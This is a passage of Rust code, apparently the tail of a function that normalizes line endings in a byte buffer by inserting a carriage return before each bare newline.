    let mut o = Vec::with_capacity(h.len() + 16);
    for (i, c) in h.iter().enumerate() {
        if *c == b'\n' && (i == 0 || h[i - 1] != b'\r') {
            o.push(b'\r');
        }
        o.push(*c);
    }
    o
}
